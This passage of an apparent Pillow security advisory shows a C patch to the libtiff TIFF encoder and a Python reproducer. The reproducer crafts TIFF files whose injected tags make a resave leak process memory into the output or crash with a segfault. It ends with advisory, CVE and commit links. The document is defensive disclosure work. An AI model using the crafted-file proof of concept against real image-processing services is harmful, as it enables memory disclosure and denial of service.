                 PyErr_SetString(PyExc_ValueError, "Incorrect tag value type");
                 return NULL;
             }
-            status = ImagingLibTiffSetField(
+            status = set_tiff_array_field(
                 &encoder->state,
-                (ttag_t)key_int,
+                key_int,
+                passcount,
                 PyBytes_Size(value),
                 PyBytes_AsString(value)
             );
@@ -909,8 +1044,8 @@ PyImaging_LibTiffEncoderNew(PyObject *self, PyObject *args) {
                     for (i = 0; i < len; i++) {
                         av[i] = (UINT16)PyLong_AsLong(PyTuple_GetItem(value, i));
                     }
-                    status = ImagingLibTiffSetField(
-                        &encoder->state, (ttag_t)key_int, len, av
+                    status = set_tiff_array_field(
+                        &encoder->state, key_int, passcount, len, av
                     );
                     free(av);
                 }
@@ -922,8 +1057,8 @@ PyImaging_LibTiffEncoderNew(PyObject *self, PyObject *args) {
                     for (i = 0; i < len; i++) {
                         av[i] = (UINT32)PyLong_AsLong(PyTuple_GetItem(value, i));
                     }
-                    status = ImagingLibTiffSetField(
-                        &encoder->state, (ttag_t)key_int, len, av
+                    status = set_tiff_array_field(
+                        &encoder->state, key_int, passcount, len, av
                     );
                     free(av);
                 }
@@ -935,8 +1070,8 @@ PyImaging_LibTiffEncoderNew(PyObject *self, PyObject *args) {
                     for (i = 0; i < len; i++) {
                         av[i] = (INT8)PyLong_AsLong(PyTuple_GetItem(value, i));
                     }
-                    status = ImagingLibTiffSetField(
-                        &encoder->state, (ttag_t)key_int, len, av
+                    status = set_tiff_array_field(
+                        &encoder->state, key_int, passcount, len, av
                     );
                     free(av);
                 }
@@ -948,8 +1083,8 @@ PyImaging_LibTiffEncoderNew(PyObject *self, PyObject *args) {
                     for (i = 0; i < len; i++) {
                         av[i] = (INT16)PyLong_AsLong(PyTuple_GetItem(value, i));
                     }
-                    status = ImagingLibTiffSetField(
-                        &encoder->state, (ttag_t)key_int, len, av
+                    status = set_tiff_array_field(
+                        &encoder->state, key_int, passcount, len, av
                     );
                     free(av);
                 }
@@ -961,8 +1096,8 @@ PyImaging_LibTiffEncoderNew(PyObject *self, PyObject *args) {
                     for (i = 0; i < len; i++) {
                         av[i] = (INT32)PyLong_AsLong(PyTuple_GetItem(value, i));
                     }
-                    status = ImagingLibTiffSetField(
-                        &encoder->state, (ttag_t)key_int, len, av
+                    status = set_tiff_array_field(
+                        &encoder->state, key_int, passcount, len, av
                     );
                     free(av);
                 }
@@ -974,8 +1109,8 @@ PyImaging_LibTiffEncoderNew(PyObject *self, PyObject *args) {
                     for (i = 0; i < len; i++) {
                         av[i] = (FLOAT32)PyFloat_AsDouble(PyTuple_GetItem(value, i));
                     }
-                    status = ImagingLibTiffSetField(
-                        &encoder->state, (ttag_t)key_int, len, av
+                    status = set_tiff_array_field(
+                        &encoder->state, key_int, passcount, len, av
                     );
                     free(av);
                 }
@@ -987,12 +1122,12 @@ PyImaging_LibTiffEncoderNew(PyObject *self, PyObject *args) {
                     for (i = 0; i < len; i++) {
                         av[i] = PyFloat_AsDouble(PyTuple_GetItem(value, i));
                     }
-                    status = ImagingLibTiffSetField(
-                        &encoder->state, (ttag_t)key_int, len, av
+                    status = set_tiff_array_field(
+                        &encoder->state, key_int, passcount, len, av
                     );
                     free(av);
                 }
-            } else if (type == TIFF_RATIONAL) {
+            } else if (type == TIFF_RATIONAL || type == TIFF_SRATIONAL) {
                 FLOAT32 *av;
                 /* malloc check ok, calloc checks for overflow */
                 av = calloc(len, sizeof(FLOAT32));
@@ -1000,8 +1135,9 @@ PyImaging_LibTiffEncoderNew(PyObject *self, PyObject *args) {
                     for (i = 0; i < len; i++) {
                         av[i] = (FLOAT32)PyFloat_AsDouble(PyTuple_GetItem(value, i));
                     }
-                    status =
-                        ImagingLibTiffSetField(&encoder->state, (ttag_t)key_int, av);
+                    status = set_tiff_array_field(
+                        &encoder->state, key_int, passcount, len, av
+                    );
                     free(av);
                 }
             }
diff --git a/src/libImaging/TiffDecode.c b/src/libImaging/TiffDecode.c
index 8a57c523d..e14dd50bb 100644
--- a/src/libImaging/TiffDecode.c
+++ b/src/libImaging/TiffDecode.c
@@ -923,6 +923,29 @@ ImagingLibTiffMergeFieldInfo(
     return TIFFMergeFieldInfo(clientstate->tiff, info, n);
 }
 
+int
+ImagingLibTiffFindField(
+    ImagingCodecState state,
+    int key,
+    TIFFDataType *field_type,
+    int *passcount,
+    int *writecount
+) {
+    // Look up libtiff's own definition of a tag. TIFFMergeFieldInfo does not
+    // replace the definition of a tag that libtiff already knows, so this is
+    // what TIFFSetField will use for such tags.
+    TIFFSTATE *clientstate = (TIFFSTATE *)state->context;
+    const TIFFField *fip = TIFFFindField(clientstate->tiff, (ttag_t)key, TIFF_ANY);
+
+    if (!fip) {
+        return 0;
+    }
+    *field_type = TIFFFieldDataType(fip);
+    *passcount = TIFFFieldPassCount(fip);
+    *writecount = TIFFFieldWriteCount(fip);
+    return 1;
+}
+
 int
 ImagingLibTiffSetField(ImagingCodecState state, ttag_t tag, ...) {
     // after tif_dir.c->TIFFSetField.
diff --git a/src/libImaging/TiffDecode.h b/src/libImaging/TiffDecode.h
index c31d0b9d8..ee1e4a5f9 100644
--- a/src/libImaging/TiffDecode.h
+++ b/src/libImaging/TiffDecode.h
@@ -41,6 +41,14 @@ ImagingLibTiffMergeFieldInfo(
     ImagingCodecState state, TIFFDataType field_type, int key, int is_var_length
 );
 extern int
+ImagingLibTiffFindField(
+    ImagingCodecState state,
+    int key,
+    TIFFDataType *field_type,
+    int *passcount,
+    int *writecount
+);
+extern int
 ImagingLibTiffSetField(ImagingCodecState state, ttag_t tag, ...);
 
 /*
```

#### The reproducer

<details>
<summary>Reproducer — <code>repro</code>, 2,545 bytes (click to open)</summary>

Its last line is `BUG` when the issue triggers and `OK` when it does not. Re-run on a clean build of that commit it printed `BUG`.

```python
#!/usr/bin/env python3
# Pillow libtiff writer: a count-1 integer tag copied from the source TIFF is passed to
# TIFFSetField() as one scalar vararg; for tags libtiff itself defines as arrays it is
# consumed as a byte COUNT (DNGPrivateData 50740 -> N bytes of process memory written
# into the output) or as a POINTER (ActiveArea 50829 -> SIGSEGV).  Application side is
# the ordinary "open upload, save as TIFF" (compression is inherited -> libtiff writer).
import io, struct, subprocess, sys, resource
from PIL import Image

def upload(tag, value):
    """Pillow-written 16x16 LZW TIFF, plus one extra IFD entry <tag> LONG[1] = value."""
    b = io.BytesIO()
    Image.new("RGB", (16, 16), "red").save(b, "TIFF", compression="tiff_lzw")
    data = bytearray(b.getvalue()); assert data[:4] == b"II*\0"
    (off,) = struct.unpack_from("<I", data, 4)
    (n,) = struct.unpack_from("<H", data, off)
    ents = [bytes(data[off + 2 + 12 * i: off + 14 + 12 * i]) for i in range(n)]
    ents.append(struct.pack("<HHII", tag, 4, 1, value))
    ents.sort(key=lambda e: struct.unpack_from("<H", e)[0])
    data += b"\0" * (len(data) & 1); new_off = len(data)
    data += struct.pack("<H", len(ents)) + b"".join(ents) + struct.pack("<I", 0)
    struct.pack_into("<I", data, 4, new_off)
    return bytes(data)

def resave(src):                       # the whole "service"
    im = Image.open(io.BytesIO(src)); out = io.BytesIO(); im.save(out, "TIFF")
    return out.getvalue()

if len(sys.argv) > 1 and sys.argv[1] == "child":
    resource.setrlimit(resource.RLIMIT_CORE, (0, 0))
    resave(upload(50829, 64)); sys.exit(0)

print("PIL core:", Image.core.__file__)
ctl = Image.open(io.BytesIO(resave(upload(65000, 4096)))).tag_v2.get(65000)
print("control  tag 65000=4096 ->", repr(ctl))

N = 65536
src = upload(50740, N)
try:
    v = Image.open(io.BytesIO(resave(src))).tag_v2.get(50740)
except (ValueError, RuntimeError) as e:   # a fixed Pillow may reject the tag
    v = e
leak = isinstance(v, bytes) and len(v) == N and v[:64] not in src
print(f"leak     tag 50740={N} from a {len(src)}-byte upload ->",
      f"{len(v)} bytes not present in input, head {v[:32].hex()}" if leak else repr(v)[:80])
if leak:
    so = open(Image.core.__file__, "rb").read()
    print("         leaked bytes found in _imaging.so at file offset", hex(so.find(v[:256])))

rc = subprocess.call([sys.executable, __file__, "child"])
crash = rc in (-11, 139)
print("crash    tag 50829=64 -> child exit", rc, "(SIGSEGV)" if crash else "")
print("BUG" if leak or crash else "OK")
```
</details>

---

## References

- WEB: <https://github.com/python-pillow/Pillow/security/advisories/GHSA-xvh5-g6gv-559v>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-112902>
- WEB: <https://github.com/github/advisory-database/pull/10903>
- WEB: <https://github.com/python-pillow/Pillow/pull/10227>
- WEB: <https://github.com/python-pillow/Pillow/commit/570df030c0d30c2bf5336b2ab59f3902d8ab0b6d>
- WEB: <https://github.com/python-pillow/Pillow/commit/af56ace297b0991d02988fcc2ea933e4824b4fb3>
- PACKAGE: <https://github.com/python-pillow/Pillow>
- WEB: <https://github.com/python-pillow/Pillow/releases/tag/13.0.0>
